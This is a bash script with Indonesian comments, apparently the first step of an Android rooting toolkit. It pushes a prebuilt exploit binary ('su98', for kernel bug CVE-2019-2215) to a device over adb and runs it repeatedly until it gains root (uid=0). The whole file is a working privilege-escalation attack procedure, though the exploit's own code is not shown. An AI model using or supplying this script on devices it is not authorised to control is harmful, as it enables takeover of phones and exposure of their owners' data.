#!/usr/bin/env bash
# Langkah 1: root sementara lewat CVE-2019-2215 (su98).
# Pakai: ./scripts/01-temp-root.sh [serial-adb]
set -euo pipefail
cd "$(dirname "$0")/.."
SERIAL="${1:-${SERIAL:-}}"
A=(adb); [ -n "$SERIAL" ] && A+=(-s "$SERIAL")

"${A[@]}" push files/su98 /data/local/tmp/su98
"${A[@]}" shell 'chmod 755 /data/local/tmp/su98; cd /data/local/tmp && cp su98 su && chmod 755 su
for i in 1 2 3 4 5; do
  out=$(./su -c id 2>&1 || true)
  case "$out" in *uid=0*) echo "OK: $out"; exit 0;; esac
  echo "percobaan $i gagal, ulang..."
done
echo "GAGAL: exploit tidak berhasil (kernel sudah dipatch?)"; exit 1'
